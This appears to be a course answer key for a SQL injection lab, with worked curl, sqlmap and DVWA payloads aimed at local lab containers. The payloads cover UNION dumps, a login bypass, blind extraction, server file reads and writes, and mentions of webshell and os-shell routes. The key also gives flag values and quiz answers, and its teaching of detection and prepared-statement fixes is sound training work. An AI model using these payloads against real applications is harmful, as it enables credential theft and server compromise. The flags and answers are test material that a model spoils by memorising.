# Answers: SQL Injection — discover, classify, and exploit

Course: WEB-200 (Web Attacks with Kali Linux) · Module 06 · Level 200 (OSWA)

Full worked solutions for `lab/README.md`. All payloads are verified against the lab's pinned
containers: MySQL shop at `http://localhost:8081`, PostgreSQL shop at `http://localhost:8082`, DVWA at
`http://localhost:8080`. Exact bytes (version strings, timings) vary by host — verify against *your*
responses, which is the skill. A self-check quiz is at the end.

> Every command here targets only the lab containers on `127.0.0.1`.
> Reminder on comments: MySQL needs `-- ` (trailing space); in a URL write `-- -`. PostgreSQL accepts
> bare `--`. The search sink wraps your input in `LIKE '%…%'`, so to keep the query valid you usually
> **close the `LIKE` with `%'` (or `'`) and comment the trailing `%'` away**.

---

## Exercise 1 — Discover and classify (warm-up)

**Break it.** One quote in `search`:

```bash
curl -s -G 'http://localhost:8081/' --data-urlencode "search='"
```

MySQL returns, verbatim:

```
SQL error: SQLSTATE[42000]: Syntax error or access violation: 1064 You have an error in your SQL
syntax; ... near '%'' at line 1
```

PostgreSQL (`:8082`) returns:

```
SQL error: SQLSTATE[42601]: Syntax error: 7 ERROR:  unterminated quoted string at or near "'"
```

**Read it.** (a) Injection exists — our quote changed the SQL, not the data. (b) Engine: MySQL error
code `1064`/`SQLSTATE 42000` vs PostgreSQL `SQLSTATE 42601` identify the backend. (c) Context: the
trailing `%'` in the MySQL message is the tail of `LIKE '%…%'` — we are inside a **quoted string**.

**Prove it** with a true/false pair that stays valid (close the `LIKE`, comment the tail):

```bash
# TRUE  -> the laptops come back
curl -s -G 'http://localhost:8081/' --data-urlencode "search=Laptop%' AND '1'='1'-- -"
# FALSE -> no rows
curl -s -G 'http://localhost:8081/' --data-urlencode "search=Laptop%' AND '1'='2'-- -"
```

The only difference is `1=1` vs `1=2`, yet the result set flips — proof of SQL execution with no error
needed. (`OR '1'='1'` on a non-matching base like `zzz` is an equally good pair.)

**Dead end worth knowing:** `search=Laptop' AND '1'='1` *without* a comment returns nothing, because
the developer's trailing `%'` turns the last comparison into `'1'='1%'` (false). Always neutralise the
tail.

## Exercise 2 — UNION-based extraction, FLAG 1 (MySQL)

**Column count.**

```bash
for n in 1 2 3 4; do
  echo -n "ORDER BY $n: "
  curl -s -G 'http://localhost:8081/' --data-urlencode "search=zzz' ORDER BY $n-- -" \
    | grep -q 'SQL error' && echo ERROR || echo ok
done
# 1 ok, 2 ok, 3 ok, 4 ERROR  -> three columns
```

Confirm with NULLs: `search=zzz' UNION SELECT NULL,NULL,NULL-- -` is valid.

**String columns & fingerprint.** Use a non-matching base (`zzz`) so only the injected row shows:

```bash
curl -s -G 'http://localhost:8081/' \
  --data-urlencode "search=zzz' UNION SELECT @@version, current_user(), 1-- -"
# -> 8.0.40 | webapp@% | 1.00   (columns 1 and 2 render strings; column 3 is the numeric price)
```

Add the schema name with `database()` if you like (`shopdb`).

**Enumerate the catalog (Module 05 over the injection).**

```bash
curl -s -G 'http://localhost:8081/' \
  --data-urlencode "search=zzz' UNION SELECT table_name, column_name, 1 FROM information_schema.columns WHERE table_schema=database()-- -"
# Reveals products(...), users(...,secret), and flags(label,value) -- flags is never shown by the UI.
```

**Dump the flag.**

```bash
curl -s -G 'http://localhost:8081/' \
  --data-urlencode "search=zzz' UNION SELECT label, value, 1 FROM flags-- -"
```

**FLAG 1 = `WEB200{union_based_1a2b}`.** Column count 3; table `flags`.

## Exercise 3 — Authentication bypass, FLAG 2 (MySQL)

The query is `… WHERE username='<u>' AND password='<md5(p)>'`. The password is md5'd before it is
concatenated (awkward to inject through), so target the raw `username`. Comment the password check:

```bash
curl -s -c cookies.txt -d "username=admin'-- -" -d "password=whatever" 'http://localhost:8081/login.php'
```

The effective SQL is `… WHERE username='admin'-- -' AND password='…'` — everything from `-- -` is a
comment, so the engine returns the `admin` row and the app logs you in as admin.

**FLAG 2 = `WEB200{auth_bypass_e5f6}`** on the admin dashboard. Equivalent payloads:
`' OR 1=1-- -` (first row, usually admin) or `' OR role='admin'-- -`. It works because the username
stopped being a value and became logic.

## Exercise 4 — Boolean-blind extraction, FLAG 3 (MySQL)

The oracle: `product.php?id=` says *"Product available"* (true) or *"No such product"* (false).

```bash
curl -s -G 'http://localhost:8081/product.php' --data-urlencode "id=1' AND '1'='1'-- -"  # available
curl -s -G 'http://localhost:8081/product.php' --data-urlencode "id=1' AND '1'='2'-- -"  # not found
```

**Length**, then **per-character binary search** on the ASCII code:

```bash
# length:
curl -s -G 'http://localhost:8081/product.php' \
  --data-urlencode "id=1' AND LENGTH((SELECT secret FROM users WHERE username='admin'))=24-- -"
# character 1 > 77 (ASCII 'W' = 87):
curl -s -G 'http://localhost:8081/product.php' \
  --data-urlencode "id=1' AND ASCII(SUBSTRING((SELECT secret FROM users WHERE username='admin'),1,1))>77-- -"
```

Doing 24 characters by hand is the point once, then automate. The shipped helper does exactly this:

```bash
python3 blind_extract.py
# [+] secret length = 24
# WEB200{blind_bool_c3d4}
# [+] recovered: WEB200{blind_bool_c3d4}
```

**FLAG 3 = `WEB200{blind_bool_c3d4}`**, recovered with no error message and no reflected row — only the
available/not-found bit. (`blind_extract.py` is in this folder.)

## Exercise 5 — Time-based blind confirmation (MySQL + PostgreSQL)

Gate a delay on a condition and read the answer off the clock.

```bash
# MySQL:
curl -s -o /dev/null -w 'TRUE  %{time_total}s\n' -G 'http://localhost:8081/product.php' \
  --data-urlencode "id=1' AND IF(1=1,SLEEP(3),0)-- -"     # ~3.0s
curl -s -o /dev/null -w 'FALSE %{time_total}s\n' -G 'http://localhost:8081/product.php' \
  --data-urlencode "id=1' AND IF(1=2,SLEEP(3),0)-- -"     # ~0.0s

# PostgreSQL (different function + conditional):
curl -s -o /dev/null -w 'PG    %{time_total}s\n' -G 'http://localhost:8082/product.php' \
  --data-urlencode "id=1' AND CASE WHEN (1=1) THEN pg_sleep(3) ELSE pg_sleep(0) END IS NOT NULL-- -"  # ~3.0s
```

Stretch (data oracle): swap the constant for a character test — identical logic to Exercise 4:

```bash
curl -s -o /dev/null -w '%{time_total}s\n' -G 'http://localhost:8081/product.php' \
  --data-urlencode "id=1' AND IF(ASCII(SUBSTRING((SELECT secret FROM users WHERE username='admin'),1,1))=87,SLEEP(3),0)-- -"  # ~3s confirms char 1 = 'W'
```

**TASK met:** ~3s for true, sub-second for false, on both engines, with MySQL's `IF(…,SLEEP(n),0)` vs
PostgreSQL's `CASE WHEN … THEN pg_sleep(n) …`. Always baseline the normal time and use a margin (3–5s)
so jitter can't flip a bit.

## Exercise 6 — Dialect tour + DVWA

**PostgreSQL UNION (`:8082`).** The method is identical; the deltas you must make:

```bash
# Column 3 maps to price (numeric) -- a string there errors, so keep it numeric/NULL:
curl -s -G 'http://localhost:8082/' --data-urlencode "search=zzz' UNION SELECT 'AAA','BBB','CCC'-- -"
#   -> SQLSTATE[22P02] invalid input syntax for type numeric: "CCC"
# Fingerprint uses current_user (no parentheses) and version():
curl -s -G 'http://localhost:8082/' --data-urlencode "search=zzz' UNION SELECT version(), current_user, 1-- -"
# Catalog scopes to the 'public' schema, not database():
curl -s -G 'http://localhost:8082/' \
  --data-urlencode "search=zzz' UNION SELECT table_name, column_name, 1 FROM information_schema.columns WHERE table_schema='public'-- -"
# Same flag:
curl -s -G 'http://localhost:8082/' --data-urlencode "search=zzz' UNION SELECT label, value, 1 FROM flags-- -"
#   -> WEB200{union_based_1a2b}
```

Dialect deltas to record: `current_user` vs `current_user()`, `table_schema='public'` vs
`database()`, bare `--` vs `-- `, and strict column typing (numeric column rejects strings).

**DVWA.** Log in `admin`/`password`, *Create / Reset Database*.
- **SQL Injection, Low:** `User ID` = `1' OR '1'='1` returns all users; `1' UNION SELECT user, password
  FROM users-- -` dumps credential hashes. Column count is 2 here (`ORDER BY 3` errors).
- **Medium:** the `id` is submitted via POST and the app uses `mysqli_real_escape_string`, so quotes
  are escaped — but the parameter is *numeric* (unquoted in the query), so you inject **without a
  quote**: `1 UNION SELECT user, password FROM users-- -` (tamper the POST body in Burp; the dropdown
  hides it).
- **High:** the id arrives from a session value set on a separate page, so you edit that request in
  Burp, not the URL — then `1' UNION SELECT user, password FROM users-- -`.
- **SQL Injection (Blind), Low:** boolean oracle — `1' AND 1=1-- -` ("User ID exists") vs
  `1' AND 1=2-- -` ("MISSING"); extract with `SUBSTRING`/`ASCII` as in Exercise 4. **Medium:** numeric,
  POST-based — drop the quote and tamper the body. If no boolean difference is visible, fall back to
  `AND SLEEP(3)` timing.

**Success:** FLAG 1 from PostgreSQL + the delta list, and DVWA SQLi solved Low/Medium/High and Blind
Low/Medium with technique named for each.

## Exercise 7 — sqlmap + file reads

**sqlmap against the in-band search param** (recover the whole `users` table):

```bash
sqlmap -u "http://localhost:8081/?search=laptop" -p search --batch
sqlmap -u "http://localhost:8081/?search=laptop" -p search --batch --dbs
sqlmap -u "http://localhost:8081/?search=laptop" -p search --batch -D shopdb --tables
sqlmap -u "http://localhost:8081/?search=laptop" -p search --batch -D shopdb -T users --dump
# The dump's `secret` column for admin == WEB200{blind_bool_c3d4} (matches Exercise 4).
```

**sqlmap against the blind sink** (prove it without any in-band channel):

```bash
sqlmap -u "http://localhost:8081/product.php?id=1" -p id --batch --technique=BT \
       -D shopdb -T users -C username,secret --dump
```

(`--technique=BT` = Boolean + Time only — no UNION/error. For a POST request, capture it in Burp and
use `sqlmap -r request.txt`.)

**File read — where the account permits it.**

```bash
# MySQL: app account was granted FILE; default secure_file_priv is /var/lib/mysql-files/:
curl -s -G 'http://localhost:8081/' \
  --data-urlencode "search=zzz' UNION SELECT LOAD_FILE('/var/lib/mysql-files/planted_secret.txt'), NULL, 1-- -"
#   -> WEB200{file_read_mysql_7a8b}                               (FLAG 4)

# MySQL write (why it matters): INTO OUTFILE into a writable path, then read it back:
curl -s -G 'http://localhost:8081/' \
  --data-urlencode "search=zzz' UNION SELECT 'pwned-by-sqli',NULL,1 INTO OUTFILE '/var/lib/mysql-files/proof.txt'-- -"
# If that path were inside a web root, the same write would drop a webshell (RCE).

# PostgreSQL: the app role is a superuser (image default) -> pg_read_file on an absolute path:
curl -s -G 'http://localhost:8082/' \
  --data-urlencode "search=zzz' UNION SELECT pg_read_file('/planted_secret.txt'), NULL, 1-- -"
#   -> WEB200{file_read_pgsql_9c0d}                               (FLAG 5)
```

Privileges required: MySQL needs the **global `FILE`** privilege *and* a path within `secure_file_priv`
— revoke `FILE` and both read and write return NULL/error. PostgreSQL file access needs a
**superuser** (or `pg_read_server_files` membership) — connect the app as a non-superuser and
`pg_read_file` is denied. In both cases the mitigation is least privilege on the app's DB account.
sqlmap can also do this: `--file-read=/etc/passwd`, `--file-write`/`--file-dest` (MySQL),
`--os-shell` where the privileges allow it.

**Success:** sqlmap's `users` dump contains `WEB200{blind_bool_c3d4}`; FLAG 4 and FLAG 5 displayed
through the injection.

## Exercise 8 — Capstone (manual, no sqlmap)

Example chain on **MySQL** (PostgreSQL is the same with the Exercise 6 deltas):

1. **Discover/classify** — `search='` → MySQL `1064` error, quoted-string context; true/false pair
   (`Laptop%' AND '1'='1'-- -` vs `…'2'…`) confirms execution. In-band, errors + rows → error-based &
   UNION available.
2. **Enumerate** — `ORDER BY` → 3 columns; `… UNION SELECT table_name,column_name,1 FROM
   information_schema.columns WHERE table_schema=database()-- -` → `products`, `users(secret)`, `flags`.
3. **FLAG 1** — `… UNION SELECT label,value,1 FROM flags-- -` → `WEB200{union_based_1a2b}`.
4. **FLAG 2** — login `username=admin'-- -`, any password → `WEB200{auth_bypass_e5f6}`.
5. **FLAG 3** — blind oracle on `product.php?id=`, `ASCII(SUBSTRING(...))` binary search (or
   `blind_extract.py`) → `WEB200{blind_bool_c3d4}`; or confirm with the time oracle.
6. **FLAG 4** — `… UNION SELECT LOAD_FILE('/var/lib/mysql-files/planted_secret.txt'),NULL,1-- -` →
   `WEB200{file_read_mysql_7a8b}`.

**Classification:** in-band (error-based + UNION) on `search`; inferential boolean/time on
`product.php`. **The single fix:** use **parameterized queries / prepared statements** everywhere, so
input is bound as data and can never be parsed as SQL — backed by least privilege (no `FILE`, no
superuser) so even a missed spot can't read the filesystem.

---

## Self-check quiz

1. You submit `'` and the app returns a normal page with zero results and no error. Is that enough to
   conclude "not injectable"? What single follow-up test settles it?
2. The search query is `… WHERE name LIKE '%<input>%'`. Why does `laptop' AND '1'='1` return nothing,
   and what two ways can you make a true/false probe valid?
3. Give the `ORDER BY`-based method to find the column count, and say why `UNION SELECT NULL,NULL,NULL`
   is a useful cross-check.
4. On PostgreSQL your `UNION SELECT 'a','b','c'` errors but `UNION SELECT 'a','b',1` works. What rule
   are you hitting, and how does this differ from MySQL?
5. Classify each and name the extraction technique it forces: (a) the page echoes DB error text;
   (b) results are reflected in a table; (c) only "found/not found", differing by condition; (d) no
   output and no size/text difference at all.
6. Write the MySQL and the PostgreSQL payload fragment that pauses the response for 3 seconds **only
   when** a condition is true.
7. The login is `… WHERE username='<u>' AND password='<md5(p)>'`. Why is the username field the
   injectable one, and what does `admin'-- -` do to the query?
8. In boolean-blind extraction you binary-search each character's ASCII code. Roughly how many requests
   per character, and why is that far better than trying all 95 printable characters?
9. MySQL `LOAD_FILE` returned NULL even though your injection clearly works. Give two independent
   server-side reasons, and say which is the intended mitigation.
10. Name the one code change that actually stops SQLi, explain in one sentence *why* it works, and name
    one thing it does **not** protect (that you must allow-list separately).

### Answers

1. **No.** A quiet response can mean the input simply matched nothing, or that the injection landed in
   a context where the error is swallowed. Settle it with a **true/false pair** that keeps the query
   valid (e.g. `…%' AND '1'='1'-- -` vs `…'2'…`): if the result set tracks the truth value, it is
   injectable; if both behave identically, it is not (at that sink).
2. The developer's trailing `%'` turns the tail into `… AND '1'='1%'`, and `'1' = '1%'` is false, so no
   rows. Fix it either by **commenting the tail** (`laptop%' AND '1'='1'-- -`) or by **balancing** the
   quote/percent yourself so the whole statement stays syntactically valid.
3. Increase `n` in `ORDER BY n` until the engine errors ("Unknown column 'n'"); the last value that
   works is the column count. `UNION SELECT NULL,NULL,…` cross-checks the *count* independently of
   column *types*, because `NULL` is compatible with every type — so a failure there is a count
   problem, not a type problem.
4. PostgreSQL enforces **type compatibility per UNION column position**: the third position is the
   `numeric` price column, so a string there raises `invalid input syntax for type numeric`. MySQL is
   lax and will coerce, so all three positions accept strings. Keep non-string positions numeric/NULL
   on PostgreSQL (and SQL Server).
5. (a) in-band **error-based** — read data from forced error messages; (b) in-band **UNION-based** —
   append `UNION SELECT`; (c) inferential **boolean-based blind** — one yes/no bit per request; (d)
   inferential **time-based blind** — gate a delay on the condition and read it off the clock.
6. MySQL: `IF(<cond>, SLEEP(3), 0)`. PostgreSQL:
   `CASE WHEN (<cond>) THEN pg_sleep(3) ELSE pg_sleep(0) END` (used so it returns a value you can place
   in a boolean context, e.g. `… IS NOT NULL`).
7. The password is `md5()`-hashed *before* it is concatenated, so attacker bytes there are mangled into
   a 32-char hex string and can't form SQL; the username is concatenated **raw**. `admin'-- -` closes
   the username literal and comments out ` AND password='…'`, so the engine authenticates whoever
   matches `username='admin'` — the admin — with no password check.
8. About **7 requests per character** (log2 of the ~95-value printable range, 32–126). A binary search
   needs ~7 yes/no questions to pin one value, versus up to 95 equality probes for a linear scan —
   roughly an order of magnitude fewer requests, which matters hugely over a slow blind channel.
9. Any two of: the DB account **lacks the global `FILE` privilege**; the path is **outside
   `secure_file_priv`**; the file is **not world-readable** by the `mysqld` OS user; or the file does
   not exist. The **intended mitigation** is not granting `FILE` to the application account (least
   privilege) — the others are incidental.
10. **Parameterized queries / prepared statements.** They send the fixed SQL text and the user values
    to the engine on separate channels, so input is only ever treated as a bound value and can never be
    re-parsed as SQL syntax. It does **not** cover dynamic **identifiers** (table/column names) or
    `ORDER BY` direction, which are not bindable and must be validated against an allow-list.
